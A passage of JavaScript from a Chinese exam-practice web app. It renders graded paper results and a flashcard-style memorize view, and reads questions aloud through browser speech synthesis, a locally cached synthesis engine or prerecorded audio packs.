      return '<div class="' + c + '"><b>' + L + '</b><span>' + esc(t) + '</span><i>' + tag + '</i></div>';
    }).join("");
    var fullHtml = "";
    if (SET.read === "full") {
      var cached = store.cache[q.id];
      var t = rec || { p: [], ok: false };
      var trap = cached && cached.trap ? cached.trap : defaultTrap(q, t);
      var anchor = cached && cached.anchor ? cached.anchor : defaultAnchor(q);
      fullHtml = '<div class="rfull"><div class="rfull-h">解析</div>' +
        '<div class="rfull-body">' + esc(whyText(q)) + '</div>' +
        '<dl><dt>' + (rec && rec.ok ? "易错点" : "错因") + '</dt><dd>' + esc(trap) + '</dd></dl>' +
        '<div class="expl-sub">' + esc(schedLine(q)) + '</div>' +
        '<div class="anchor">视觉锚点：' + esc(anchor) + '</div></div>';
    }
    return '<div class="ritem"><div class="rhead">' +
      '<span class="mono">第 ' + (q.no || "—") + ' 题</span>' +
      '<span class="pill">' + (TYPE[q.t] || "单选") + '</span>' +
      '<span class="rstate ' + cls + '">' + state + '</span>' +
      '<span class="rmix">你 ' + (picks.length ? picks.join("、") : "—") + ' · 正确 ' + (right.join("、") || "—") + '</span>' +
      '<button class="linkbtn" data-go="' + q.id + '">回原题</button>' +
      '<button class="linkbtn" data-mem="' + q.id + '">背这题</button></div>' +
      '<div class="rstem">' + markWords(esc(q.q)) + '</div>' + opts + fullHtml + '</div>';
  }

  function paperResultHTML(st) {
    var filter = PP.filter;
    var list = paperResultList();
    var filters = [["all", "全部 " + st.total], ["wrong", "错题 " + st.wrong], ["undo", "未做 " + st.undo], ["right", "已对 " + st.right]];
    var chips = filters.map(function (f) {
      return '<button class="chip' + (filter === f[0] ? " on" : "") + '" data-ppfilter="' + f[0] + '">' + f[1] + '</button>';
    }).join("");
    var views = '<div class="rview">' +
      '<button data-rview="single" class="' + (PP.resultView === "single" ? "on" : "") + '">逐题看</button>' +
      '<button data-rview="list" class="' + (PP.resultView === "list" ? "on" : "") + '">整卷列表</button></div>';
    var head = ppKvHtml(st) + '<div class="pp-filter">' + chips + views + '</div>';
    if (PP.resultView === "list") {
      var rows = list.map(paperResultRow).join("");
      return head +
        '<div class="rnote">阅卷按已答记录计算；未答题也列出正确答案，用于整卷观摩。正确答案来自题库数据，不是本次作答结果。</div>' +
        (rows || '<div class="pp-empty">这个筛选下没有题</div>');
    }
    if (!list.length) return head + '<div class="pp-empty">这个筛选下没有题</div>';
    var i = Math.min(PP.ri, list.length - 1);
    if (i < 0) i = 0;
    var nav = '<div class="rnav"><button class="btn-line" data-rgo="-1">上一题</button>' +
      '<span class="mono">第 ' + (i + 1) + ' / ' + list.length + ' 题</span>' +
      '<button class="btn-line" data-rgo="1">下一题</button>' +
      '<span class="cap">未答题也列出正确答案；点「背这题」直接背。</span></div>';
    return head + nav + paperResultRow(list[i]) +
      '<div class="fb-actions"><span class="cap">答案来自题库数据，不是本次作答结果。</span>' +
      '<button class="btn-main next" data-rgo="1">' + (i + 1 === list.length ? "回到第一题" : "继续下一题") + '</button></div>';
  }

  function paperDrillWrong() {
    var list = PP.items.filter(function (q) { return isWrongNow(q); });
    if (!list.length) { flashNav("这套卷还没有错题"); return; }
    closeOverlay("paperOv");
    openDrill("wrong", "wrong", list, PP.title + " · 错题重做");
  }

  /* ---------- 背题模式 ---------- */
  var MEM = { items: [], i: 0, title: "", veil: false };

  function openMem(items, idx, title) {
    MEM.items = items.slice();
    MEM.i = idx || 0;
    MEM.title = title || "当前题库";
    MEM.veil = false;
    renderMem();
    openOverlay("memOv");
  }

  function renderMem() {
    var q = MEM.items[MEM.i];
    var card = document.getElementById("memCard");
    card.classList.toggle("veil", MEM.veil);
    document.getElementById("memVeil").textContent = MEM.veil ? "放开答案" : "遮住答案";
    if (!q) {
      document.getElementById("memMeta").textContent = "";
      document.getElementById("memBody").innerHTML = '<div class="empty">没有题</div>';
      return;
    }
    var rec = store.ans[q.id];
    var picks = rec ? (rec.p || []) : [];
    var tier = TIER[q.tier] || { t: "未分档", d: "" };
    var state = !rec ? "还没作答" : (rec.ok ? "答对过" : "答错过");
    document.getElementById("memMeta").textContent = "第 " + (MEM.i + 1) + " / " + MEM.items.length +
      " 题 · " + (TYPE[q.t] || "单选") + " · " + tier.t + " · " + (q.topic || "未归类") + " · " + state;
    var opts = (q.o || []).map(function (t, i) {
      var right = (q.a || []).indexOf(LETTERS[i]) > -1;
      var sel = picks.indexOf(LETTERS[i]) > -1;
      var cls = "mem-opt";
      if (!MEM.veil && right) cls += " right";
      else if (!MEM.veil && sel) cls += " wrong";
      return '<div class="' + cls + '"><b>' + LETTERS[i] + '</b><span>' + esc(t) + '</span></div>';
    }).join("");
    var right = (q.a || []).slice().sort().join("、");
    var trap = (store.cache[q.id] && store.cache[q.id].trap) || (rec ? defaultTrap(q, rec) : "先自己口头答一遍，再放开答案核对。");
    var anchor = (store.cache[q.id] && store.cache[q.id].anchor) || defaultAnchor(q);
    document.getElementById("memBody").innerHTML =
      '<div class="mem-stem">' + markWords(esc(q.q)) + '</div>' +
      '<div class="mem-opts">' + opts + '</div>' +
      (MEM.veil ? '<div class="mem-veil-tip">答案已遮住：先口头说一遍题干在问什么、正确项是哪几个，再点「放开答案」核对。</div>' : '') +
      '<div class="mem-ans">正确答案：' + right + '　' + esc(ansText(q)) + '</div>' +
      '<div class="mem-expl"><span class="lab">解析</span>' + esc(whyText(q)) +
      '<dl><dt>' + (rec && rec.ok ? "易错点" : "错因") + '</dt><dd>' + esc(trap) + '</dd>' +
      '<dt>视觉锚点</dt><dd>' + esc(anchor) + '</dd></dl>' +
      (rec ? '<div class="choice ' + (rec.ok ? "ok" : "") + '">' + (rec.ok ? "" : "") + ' 你的选择：' + esc((rec.p || []).join("、") || "未选") +
        (ansPickText(q, rec.p) ? '（' + esc(ansPickText(q, rec.p)) + '）' : '') + '</div>' : '<div class="expl-sub">还没作答：先遮住答案自己说一遍，再放开。</div>') +
      '<div class="expl-sub">' + esc(schedLine(q)) + '</div></div>';
  }

  function memGo(d) {
    if (!MEM.items.length) return;
    MEM.i = (MEM.i + d + MEM.items.length) % MEM.items.length;
    MEM.veil = false;
    renderMem();
  }

  /* ---------- 听题播报：把一套题读出来，闭眼听、走路听 ----------
     只用浏览器自带的 speechSynthesis，不联网、不装包；
     一次只读一道题，读完按设定的间隔接下一题，随时能停。
     播报本身不写作答记录——听一遍不等于做过，正确率不被污染。 */
  var TTS = {
    items: [], i: 0, on: false, paused: false, pendingNext: false, gen: 0, timer: null, rep: 0,
    chunks: [], ci: 0, voice: null, voices: [], blk: null,
    opt: { body: "qa", rate: 1, gap: 700, repeat: 1, order: "seq", veil: false, scope: "cur", voiceURI: "" }
  };
  var TTS_KEY = "ld.tts.v1";

  /* 预生成语音包已下线：全站统一走站内合成引擎（覆盖 3095 题），
     原来 35 题 + 145 题的 mp3（约 18MB）不再随仓库走，机制留着以后要加包再用。 */
  var VOICE_PACKS = [];
  var VP = { packs: {}, loading: {}, audio: null };

  function vpEnsure(setKey) {
    if (!setKey) return Promise.resolve(null);
    if (VP.packs[setKey] !== undefined) return Promise.resolve(VP.packs[setKey]);
    if (VP.loading[setKey]) return VP.loading[setKey];
    var url = "audio/" + setKey + "/index.json";
    var p = fetch(url, { cache: "force-cache" })
      .then(function (r) { if (!r.ok) throw new Error("pack " + setKey + " " + r.status); return r.json(); })
      .then(function (j) {
        var map = {};
        (j.items || []).forEach(function (it) { map[Number(it.no)] = it; });
        j.map = map;
        /* 块包：一段音频含好几题，按题号区间查 */
        j.blockOf = function (no) {
          var bs = j.blocks || [];
          for (var i = 0; i < bs.length; i++) {
            if (no >= bs[i].from && no <= bs[i].to) return bs[i];
          }
          return null;
        };
        VP.packs[setKey] = j;
        return j;
      })
      .catch(function () { VP.packs[setKey] = null; return null; });
    VP.loading[setKey] = p;
    return p;
  }

  function vpPackOf(q) {
    var uri = String(TTS.opt.voiceURI || "");
    if (uri.indexOf("pack:") !== 0) return null;
    var key = uri.slice(5);
    if (!q || q.b !== key) return null;
    return key;
  }

  function vpStop() {
    var a = VP.audio;
    if (!a) return;
    try { a.onended = null; a.onerror = null; a.ontimeupdate = null; a.pause(); } catch (e) { }
  }

  /* 语音包模式下，「念什么」那组按钮只是灰掉，不参与朗读 */
  function ttsPackUI() {
    var ov = document.getElementById("ttsOv");
    if (!ov) return;
    var on = String(TTS.opt.voiceURI || "").indexOf("pack:") === 0;
    ov.setAttribute("data-pack", on ? "1" : "0");
  }

  function ttsLoad() {
    try {
      var raw = localStorage.getItem(TTS_KEY);
      if (!raw) return;
      var o = JSON.parse(raw) || {};
      ["body", "rate", "gap", "repeat", "order", "veil", "scope", "voiceURI"].forEach(function (k) {
        if (o[k] !== undefined && o[k] !== null) TTS.opt[k] = o[k];
      });
    } catch (e) { }
  }
  function ttsSave() {
    try { localStorage.setItem(TTS_KEY, JSON.stringify(TTS.opt)); } catch (e) { }
  }

  /* 把题面清成能念的句子：去标签、空括号念「空」、下划线念「空」、空白收拢 */
  function ttsClean(s) {
    s = String(s == null ? "" : s);
    s = s.replace(/<[^>]*>/g, " ");
    s = s.replace(/[（(]\s*[）)]/g, "空");
    s = s.replace(/[（(]\s*[?？]*\s*[）)]/g, "空");
    s = s.replace(/_{2,}/g, "空");
    s = s.replace(/[ \t\u3000]+/g, " ");
    return s.trim();
  }

  function ttsAns(q) {
    var a = (q.a || []).slice().sort();
    if (q.t === "j") return a[0] === "A" ? "正确" : "错误";
    if (!a.length) return "没有给答案";
    return a.map(function (x) {
      var i = LETTERS.indexOf(x), t = (q.o || [])[i];
      return x + (t ? "、" + ttsClean(t) : "");
    }).join("；");
  }

  function ttsText(q) {
    var o = TTS.opt, ps = [];
    /* 高速档（≥1.8×）且只念题+正解时省掉“第几题·单选”这类过场话，纯听背更快 */
    var fast = o.body === "ans" && (Number(o.rate) || 1) >= 1.8;
    var head = fast ? "" : "第 " + (TTS.i + 1) + " 题。" + (TYPE[q.t] || "单选题") + "。";
    if (o.body === "ans") {
      if (head) ps.push(head);
      ps.push(ttsClean(q.q));
      /* 念答案要连带正确选项的内容，只念个字母听不出背什么 */
      var picked = (q.a || []).map(function (L) {
        var i = LETTERS.indexOf(L);
        return (i > -1 && q.o && q.o[i]) ? (L + "、" + ttsClean(q.o[i])) : L;
      }).join("；");
      ps.push("答案：" + (picked || ttsAns(q)) + "。");
    } else {
      ps.push(head);
      ps.push(ttsClean(q.q));
      if (q.t !== "j" && q.o && q.o.length) {
        q.o.forEach(function (x, i) { ps.push(LETTERS[i] + "、" + ttsClean(x) + "。"); });
      }
      if (o.body === "qa" || o.body === "qas") ps.push("答案：" + ttsAns(q) + "。");
      if (o.body === "qas" && q.ex) {
        var ex = ttsClean(whyText(q));
        if (ex) ps.push("解析：" + ex + "。");
      }
    }
    var t = ps.join(" ");
    if (o.repeat > 1) t = t + " 再念一遍。" + t;
    return t;
  }

  /* 长句切段：部分浏览器一次读太长会丢尾，按标点切到 110 字以内，逐段排队 */
  function ttsChunks(t) {
    var parts = String(t).match(/[^。！？；\n]+[。！？；\n]?/g) || [String(t)];
    var out = [], buf = "";
    parts.forEach(function (p) {
      if ((buf + p).length > 110) { if (buf) out.push(buf); buf = p; }
      else buf += p;
    });
    if (buf) out.push(buf);
    return out.length ? out : [String(t)];
  }

  function ttsScopeItems(scope) {
    scope = String(scope || "");
    var ck = (S.bank || "").indexOf("case:") === 0 ? S.bank.slice(5) : null;
    var base = (S.items && S.items.length) ? S.items.slice() : allItems().slice();
    var arr;
    if (scope.indexOf("set:") === 0) {
      /* 语音包对应的那一套：按 bank key 直接取，不受当前做题范围影响 */
      var sk = scope.slice(4);
      var cus = store.custom.filter(function (c) { return c.key === sk; })[0];
      arr = cus ? cus.questions.slice() : Q.filter(function (q) { return q.b === sk; });
    }
    else if (scope === "set") arr = ck ? buildCaseItems(ck, S.sub === "all" ? null : S.sub) : base;
    else if (scope === "case") arr = ck ? buildCaseItems(ck) : base;
    else if (scope === "wrong") arr = base.filter(isWrongNow);
    else if (scope === "undo") arr = base.filter(function (q) { return !store.ans[q.id]; });
    else if (scope === "all") arr = allItems().slice();
    else arr = base;
    if (TTS.opt.order === "rand") arr = shuffleBy(arr, "tts:" + Date.now() + ":" + arr.length);
    else if (TTS.opt.order === "wrong") {
      arr = arr.slice().sort(function (a, b) {
        return (store.wrong.indexOf(b.id) > -1 ? 1 : 0) - (store.wrong.indexOf(a.id) > -1 ? 1 : 0);
      });
    }
    return arr;
  }

  function ttsScopeLabel(scope) {
    scope = String(scope || "");
    if (scope.indexOf("set:") === 0) {
      var sk = scope.slice(4);
      var pk = VOICE_PACKS.filter(function (p) { return p.set === sk; })[0];
      return pk ? ("语音包 · " + pk.name) : shortBankName(sk);
    }
    var ck = (S.bank || "").indexOf("case:") === 0 ? S.bank.slice(5) : null;
    var nm = ck ? (CASES[ck].name + (S.sub && S.sub !== "all" ? " · " + shortBankName(S.sub) : "")) : "全部题库";
    if (scope === "set") return ck ? (CASES[ck].name + " · " + (S.sub === "all" ? "整例" : shortBankName(S.sub))) : nm;
    if (scope === "case") return ck ? CASES[ck].name : nm;
    if (scope === "wrong") return "当前范围错题";
    if (scope === "undo") return "当前范围未做";
    if (scope === "all") return "全部题库";
    return "当前做题范围";
  }

  function openTts(scope) {
    /* 播报要念的题也得先到手：范围是某套/全库时按需取，取完再开面板 */
    var need = (scope === "all") ? ["__all__"]
      : (String(scope || "").indexOf("set:") === 0 ? [String(scope).slice(4)] : keysFor(S.bank));
    if (!(LQ.total || need.every(function (k) { return LQ.ok[k]; }))) {
      bankWaiting("播报要用的题");
      ensureBanks(need).then(function () {
        bankWaited();
        openTtsNow(scope);
      }).catch(function (e) {
        bankWaited();
        flashNav("题库没取下来：" + ((e && e.message) || e));
      });
      return;
    }
    openTtsNow(scope);
  }

  function openTtsNow(scope) {
    if (!("speechSynthesis" in window)) { flashNav("这个浏览器没有语音合成，换 Chrome / Edge 试试"); return; }
    if (scope) TTS.opt.scope = scope;
    /* 语音包按需拉一次清单；没网或没这个包就自动退回系统合成 */
    VOICE_PACKS.forEach(function (p) { vpEnsure(p.set); });
    var uri = String(TTS.opt.voiceURI || "");
    if (uri.indexOf("pack:") === 0) {
      var sk = uri.slice(5);
      /* 语音包只覆盖一套题：默认范围落在这一套，别一打开就是 3000 题混系统音 */
      if (TTS.opt.scope === "cur" || TTS.opt.scope === "all") TTS.opt.scope = "set:" + sk;
    }
    ttsStop();
    TTS.items = ttsScopeItems(TTS.opt.scope);
    TTS.i = 0;
    ttsFillScopes();
    ttsFillVoices();
    renderTts();
    openOverlay("ttsOv");
    if (!TTS.items.length) flashNav("这个范围里没有题，先换一个范围");
  }

  function ttsFillScopes() {
    var sel = document.getElementById("ttsScope");
    if (!sel) return;
    var ck = (S.bank || "").indexOf("case:") === 0 ? S.bank.slice(5) : null;
    /* 题数用目录与统计给，避免为了显示个数字把全库题拉下来 */
    var bankKey0 = S.sub || curSetKey();
    var bkMeta0 = (DATA.banks || {})[bankKey0] || {};
    var setN = bkMeta0.n || (S.items || []).length;
    var caseN = ck ? (((STATS || {}).cases || {})[ck] || 0) : 0;
    var allN = (STATS && STATS.total) || allItems().length;
    var curItems = S.items || [];
    var rows = [
      ["cur", "当前做题范围（" + curItems.length + " 题）"],
      ["set", ck ? "本套 / 本库（" + setN + " 题）" : "本套 / 本库（先进一套题）"],
      ["case", ck ? "整例（" + caseN + " 题）" : "整例（先进一套题）"],
      ["wrong", "当前范围错题（" + curItems.filter(isWrongNow).length + " 题）"],
      ["undo", "当前范围未做（" + curItems.filter(function (q) { return !store.ans[q.id]; }).length + " 题）"],
      ["all", "全部题库（" + allN + " 题）"]
    ];
    var uri = String(TTS.opt.voiceURI || "");
    if (uri.indexOf("pack:") === 0) {
      var pk = VOICE_PACKS.filter(function (p) { return p.set === uri.slice(5); })[0];
      if (pk) rows.unshift(["set:" + pk.set, pk.name + "（" + pk.count + " 题 · 语音包" +
        (pk.bunch ? " · " + pk.bunch : "") + "）"]);
    }
    sel.innerHTML = rows.map(function (r) {
      return '<option value="' + r[0] + '"' + (TTS.opt.scope === r[0] ? " selected" : "") + ">" + esc(r[1]) + "</option>";
    }).join("");
  }

  /* 当前正在看的这一套：优先跟着人走，一打开就是这套的声音 */
  function curSetKey() {
    if (S.sub) return S.sub;
    var it = (S.items && S.items[0]) || null;
    return it ? (it.b || "") : "";
  }

  var LOCAL_VOICE = "local:huayan";
  function isLocalVoice() { return String(TTS.opt.voiceURI || "") === LOCAL_VOICE; }

  /* 本站自带引擎：首次要下载模型（落进浏览器缓存，之后秒开） */
  function ttsLocalBoot() {
    if (!window.TTSLocal) return;
    var el = document.getElementById("ttsRateEta");
    if (TTSLocal.ready()) { if (el) ttsRateLabel(TTS.opt.rate); return; }
    var t0 = Date.now(), pct = 0;
    TTSLocal.boot(function (f) { pct = Math.max(pct, Math.round((f || 0) * 100)); });
    if (TTS._bt) clearInterval(TTS._bt);
    TTS._bt = setInterval(function () {
      if (!el) return;
      if (TTSLocal.ready()) {
        clearInterval(TTS._bt); TTS._bt = null;
        ttsRateLabel(TTS.opt.rate);
        return;
      }
      var sec = Math.round((Date.now() - t0) / 1000);
      el.textContent = "正在把语音引擎装进本站" + (pct ? " " + pct + "%" : "") +
        "（语音包约 90MB，走国内直连，第一次要等一两分钟，已 " + sec + " 秒；装完以后秒开）";
    }, 1000);
    TTSLocal.boot().then(function () {
      if (TTS._bt) { clearInterval(TTS._bt); TTS._bt = null; }
      if (el) ttsRateLabel(TTS.opt.rate);
    }).catch(function (e) {
      if (TTS._bt) { clearInterval(TTS._bt); TTS._bt = null; }
      if (el) el.textContent = "本站引擎没装起来：" + ((e && e.message) || e) + "；可临时改用系统语音";
    });
  }

  function ttsFillVoices() {
    var sel = document.getElementById("ttsVoice");
    if (!sel) return;
    var vs = (speechSynthesis.getVoices() || []).slice();
    TTS.voices = vs;
    var zh = vs.filter(function (v) { return /^zh/i.test(v.lang || ""); });
    var list = zh.length ? zh : vs;
    var sysHtml = list.map(function (v) {
      return '<option value="' + esc(v.voiceURI) + '">' + esc(v.name + " · " + v.lang) + "</option>";
    }).join("");
    var packHtml = VOICE_PACKS.map(function (p) {
      return '<option value="pack:' + esc(p.set) + '">' +
        esc(p.name + "（预录 " + p.count + " 题 · 约 " + p.min + " 分钟）") + "</option>";
    }).join("");
    /* 主路径：本站自己带引擎，不靠系统语音，全库 3000+ 题都能念 */
    sel.innerHTML =
      '<optgroup label="本站自带合成（全题库通用 · 不用系统语音）">' +
      '<option value="' + LOCAL_VOICE + '">华言女声 · 本站合成（断网也能念）</option>' +
      "</optgroup>" +
      (list.length ? '<optgroup label="这台电脑的系统语音">' + sysHtml + "</optgroup>" : "") +
      '<optgroup label="预录音频（只覆盖做过的套）">' + packHtml + "</optgroup>";
    var want = String(TTS.opt.voiceURI || "");
    if (!want || want.indexOf("pack:") === 0) want = LOCAL_VOICE;
    var opts = Array.prototype.slice.call(sel.options);
    var hit = opts.filter(function (o) { return o.value === want; })[0];
    if (!hit) hit = opts.filter(function (o) { return o.value; })[0] || null;
    opts.forEach(function (o) { o.selected = (o === hit); });
    if (hit) TTS.opt.voiceURI = hit.value;
    if (!TTS.voice) {
      var pick = list.filter(function (v) { return v.voiceURI === TTS.opt.voiceURI; })[0];
      TTS.voice = pick || list[0] || null;
    }
    /* 只有缓存里模型分片已经齐了（上次真装完过）才偷偷预热；半截缓存或没装都不许进面板就下载 */
    if (isLocalVoice() && window.TTSLocal) {
      try {
        if (window.caches && caches.open) {
          caches.open("ld-tts-v2").then(function (c) { return c.keys(); }).then(function (ks) {
            if (ks && ks.length >= 6) ttsLocalBoot();
          }).catch(function () { });
        }
      } catch (e) { }
    }
    ttsPackUI();
  }

  function ttsRateLabel(v) {
    var el = document.getElementById("ttsRateVal");
    var x = Math.max(0.25, Number(v) || 1);
    if (el) el.textContent = x.toFixed(2) + "×";
    var eta = document.getElementById("ttsRateEta");
    if (!eta) return;
    /* 100 题大概多久：拿当前范围前 40 题的真实字数估——本站引擎按 1× 约 3.6 字/秒念，再除以倍速 */
    var chars = 0, n = 0;
    for (var i = 0; i < TTS.items.length && n < 40; i++) {
      var tx = ttsText(TTS.items[i]);
      if (tx) { chars += tx.length; n++; }
    }
    var perQ = n ? chars / n / 3.6 : (TTS.opt.body === "ans" ? 16 : 26);
    var secQ = Math.max(0.6, perQ / x);
    var totalSec = secQ * 100;
    var s = totalSec < 60 ? Math.round(totalSec) + " 秒" : (Math.round(totalSec / 6) / 10) + " 分钟";
    var ready = !!(window.TTSLocal && TTSLocal.ready && TTSLocal.ready());
    var tail = isLocalVoice()
      ? (ready ? "　按本范围题面字数估，每道约 " + (Math.round(secQ * 10) / 10) + " 秒"
        : "　本站引擎首次要装约 90MB（国内直连，一两分钟），点开始播报时装，装一次以后秒开")
      : "　系统语音档";
    eta.textContent = "这个速度念 100 题约 " + s +
      (TTS.opt.body === "ans" ? "（只念题干和正确选项）" : "") + tail;
  }

  function renderTts() {
    var stage = document.getElementById("ttsStage");
    if (!stage) return;
    var q = TTS.items[TTS.i];
    stage.classList.toggle("veil", !!TTS.opt.veil);
    var now = document.getElementById("ttsNow"), text = document.getElementById("ttsText");
    var big = document.getElementById("ttsBig"), bar = document.getElementById("ttsProgFill");
    var play = document.getElementById("ttsPlay");
    if (play) play.textContent = TTS.on ? (TTS.paused ? "继续" : "暂停") : "开始播报";
    var meta = document.getElementById("ttsMeta");
    if (meta) {
      var isPack = String(TTS.opt.voiceURI || "").indexOf("pack:") === 0;
      var packMeta = isPack ? VOICE_PACKS.filter(function (p) { return p.set === String(TTS.opt.voiceURI).slice(5); })[0] : null;
      var packNote = isPack ? (" · 语音包" + (packMeta && packMeta.mode === "blocks" ? "整块朗读" : "整题朗读")) : "";
      meta.textContent = ttsScopeLabel(TTS.opt.scope) + " · 共 " + TTS.items.length + " 题" +
        (TTS.opt.order === "rand" ? " · 随机" : (TTS.opt.order === "wrong" ? " · 错题优先" : " · 顺序")) +
        packNote;
    }
    if (!q) {
      if (now) now.textContent = "没有可播的题";
      if (text) text.textContent = "换一个范围，或者先去题库做几题。";
      if (big) big.textContent = "—";
      if (bar) bar.style.width = "0%";
      return;
    }
    if (now) now.textContent = (TTS.blk && TTS.blk.to > TTS.blk.from
      ? "第 " + TTS.blk.from + "–" + TTS.blk.to + " 题（一块连播）"
      : "第 " + (TTS.i + 1) + " / " + TTS.items.length + " 题") +
      " · " + (TYPE[q.t] || "单选") + " · " + (q.topic || "未归类") +
      (TTS.on ? (TTS.paused ? " · 已暂停" : " · 正在播") : "");
    if (big) big.textContent = (TTS.blk && TTS.blk.to > TTS.blk.from)
      ? (TTS.blk.from + "–" + TTS.blk.to)
      : ((TTS.i + 1) + " / " + TTS.items.length);
    if (text) {
      var html = "";
      if (TTS.blk && TTS.blk.to > TTS.blk.from) {
        html += '<div class="tts-blk">这一块连播第 ' + TTS.blk.from + "–" + TTS.blk.to + " 题，屏上先显示块头这一题</div>";
      }
      html += '<div class="tts-stem">' + esc(ttsClean(q.q)) + '</div>';
      if (q.t !== "j" && q.o && q.o.length) {
        var ansSet = (q.a || []).slice();
        html += '<div class="tts-opts">' + q.o.map(function (x, i) {
          var ok = TTS.opt.body === "ans" && ansSet.indexOf(LETTERS[i]) > -1;
          return '<div' + (ok ? ' class="ok"' : '') + '><b>' + LETTERS[i] + '</b>' + esc(ttsClean(x)) + '</div>';
        }).join("") + '</div>';
      }
      if (TTS.opt.body === "qa" || TTS.opt.body === "qas" || TTS.opt.body === "ans") {
        html += '<div class="tts-ansline">答案：' + esc(ttsAns(q)) + '</div>';
      }
      if (TTS.opt.body === "qas" && q.ex) html += '<div class="tts-expl">' + esc(ttsClean(whyText(q))) + '</div>';
      text.innerHTML = html;
    }
    if (bar) bar.style.width = (TTS.items.length ? ((TTS.i + 1) / TTS.items.length * 100).toFixed(1) : 0) + "%";
  }

  function ttsSpeakCurrent() {
    var q = TTS.items[TTS.i];
    if (!q) { ttsStop(); return; }
    var g = ++TTS.gen;
    TTS.chunks = ttsChunks(ttsText(q));
    TTS.ci = 0; TTS.rep = 0;
    TTS.on = true; TTS.paused = false; TTS.pendingNext = false;
    renderTts();
    var pk = vpPackOf(q);
    if (pk) { ttsPlayPack(g, pk, q); return; }
    TTS.blk = null;
    if (isLocalVoice() && window.TTSLocal) { ttsPlayLocal(g, q); return; }
    ttsSpeakChunk(g);
  }

  /* 本站自带引擎：整题一次合成，边播边把下一题先算好，听感上是连贯的 */
  function ttsPlayLocal(g, q) {
    if (!window.TTSLocal) { ttsSpeakChunk(g); return; }
    /* 引擎还没装好就先降级用系统语音，不让人盯着“正在装”干等 */
    if (!TTSLocal.ready()) { TTS.wantLocal = true; ttsLocalBoot(); ttsSpeakChunk(g); return; }
    var rate = Math.max(0.25, Math.min(8, Number(TTS.opt.rate) || 1));
    /* 先排当前题，再把后两题塞进队尾：FIFO 保证下一题先合成出来 */
    var pr = TTSLocal.speak(ttsText(q), { rate: rate });
    /* 只预排下一题：合成比播放慢，排太多只会让当前这句等更久 */
    var nx = TTS.items[TTS.i + 1];
    if (nx && !vpPackOf(nx)) TTSLocal.prefetch(ttsText(nx), rate);
    pr.then(function () {
      if (g !== TTS.gen || !TTS.on) return;
      var rep = Number(TTS.opt.repeat) || 1;
      if (rep > 1 && TTS.rep < rep - 1) { TTS.rep++; ttsPlayLocal(g, q); return; }
      TTS.rep = 0;
      ttsAfterRead(g);
    }).catch(function (e) {
      if (g !== TTS.gen || !TTS.on) return;
      if (e && e.interrupted) return;
      /* 本站引擎这一句失败：退回系统语音接着念，不把播报卡死 */
      flashNav("这一句本站合成失败，先用系统语音接上");
      ttsSpeakChunk(g);
    });
  }

  /* 一道题落在块包的哪一块，在题单里的首尾下标是多少 */
  function vpBlkBounds(pack, q, setKey) {
    var b = pack && pack.blockOf ? pack.blockOf(Number(q.no)) : null;
    if (!b) return null;
    var st = -1, en = -1;
    for (var k = 0; k < TTS.items.length; k++) {
      var nq = TTS.items[k];
      if (nq.b !== setKey) continue;
      if (Number(nq.no) === b.from) st = k;
      if (Number(nq.no) === b.to) en = k;
    }
    if (st < 0) st = TTS.i;
    if (en < st) en = st;
    return { from: b.from, to: b.to, start: st, end: en };
  }

  /* 语音包模式：直接放这一题（或这一题所在块）的 mp3；播完再按题间停接下一题 */
  function ttsPlayPack(g, setKey, q) {
    vpEnsure(setKey).then(function (pack) {
      if (g !== TTS.gen || !TTS.on) return;
      var blk = pack && pack.blocks ? vpBlkBounds(pack, q, setKey) : null;
      var it = blk ? pack.blockOf(Number(q.no)) : (pack && pack.map ? pack.map[Number(q.no)] : null);
      if (!it) { TTS.blk = null; ttsSpeakChunk(g); return; }
      /* 块模式下，本块在题单里的首尾下标：播完直接跳到块尾，块里其余题不重复念 */
      TTS.blk = blk;
      if (blk) TTS.i = blk.start;
      var a = VP.audio || (VP.audio = new Audio());
      try { a.pause(); } catch (e) { }
      a.src = "audio/" + setKey + "/" + it.file;
      a.preload = "auto";
      a.playbackRate = Math.max(0.5, Math.min(4, Number(TTS.opt.rate) || 1));
      a.onended = function () {
        if (g !== TTS.gen || !TTS.on) return;
        /* 念几遍：语音包也照做，同一条再放一次 */
        if ((Number(TTS.opt.repeat) || 1) > 1 && TTS.rep < (Number(TTS.opt.repeat) || 1) - 1) {
          TTS.rep++;
          try { a.currentTime = 0; var p2 = a.play(); if (p2 && p2.catch) p2.catch(function () { }); } catch (e) { }
          return;
        }
        TTS.rep = 0;
        /* 块模式：整块听完，落到块里最后一题，再进下一题 */
        if (TTS.blk) TTS.i = TTS.blk.end;
        ttsAfterRead(g);
      };
      a.onerror = function () { if (g !== TTS.gen || !TTS.on) return; TTS.ci = 0; TTS.blk = null; ttsSpeakChunk(g); };
      a.ontimeupdate = function () { ttsPackProgress(g, a); };
      renderTts();
      var pr = a.play();
      if (pr && pr.catch) pr.catch(function () {
        /* 浏览器拦了自动播放：停在这一题，等用户点一下继续 */
        if (g !== TTS.gen) return;
        TTS.paused = true;
        renderTts();
        flashNav("浏览器拦了自动播放，点一下「继续」");
      });
    });
  }

  function ttsPackProgress(g, a) {
    if (g !== TTS.gen || !TTS.on) return;
    var bar = document.getElementById("ttsProgFill");
    if (!bar) return;
    var n = TTS.items.length || 1;
    var d = a.duration || 0;
    var frac = d ? Math.min(1, a.currentTime / d) : 0;
    var at = TTS.i;
    if (TTS.blk && TTS.blk.end > TTS.blk.start) {
      /* 块里含多题，按播放比例摊到这几题上 */
      at = TTS.blk.start + frac * (TTS.blk.end - TTS.blk.start + 1);
      bar.style.width = ((at / n) * 100).toFixed(1) + "%";
      return;
    }
    bar.style.width = (((at + frac) / n) * 100).toFixed(1) + "%";
  }

  function ttsSpeakChunk(g) {
    if (g !== TTS.gen || !TTS.on) return;
    if (TTS.ci >= TTS.chunks.length) { ttsAfterRead(g); return; }
    var u = new SpeechSynthesisUtterance(TTS.chunks[TTS.ci++]);
    u.lang = "zh-CN";
    u.rate = TTS.opt.rate;
    u.pitch = 1;
    if (TTS.voice) u.voice = TTS.voice;
    else if (window.speechSynthesis) {
      /* 没挑过系统音色（比如本站引擎还在装、临时降级）时，自己找一个中文声，别用默认英文声念中文 */
      var vs = speechSynthesis.getVoices() || [], zh = null;
      for (var i = 0; i < vs.length; i++) {
        var nm = (vs[i].name || "") + " " + (vs[i].lang || "");
        if (/zh[-_]?(CN|Hans)|Chinese|中文|普通话/i.test(nm)) { zh = vs[i]; if (/Xiaoxiao|Huihui|Yaoyao|Kangkang|女|female|Natural/i.test(vs[i].name || "")) break; }
      }
      if (zh) u.voice = zh;
    }
    u.onend = function () { ttsSpeakChunk(g); };
    u.onerror = function () { ttsSpeakChunk(g); };
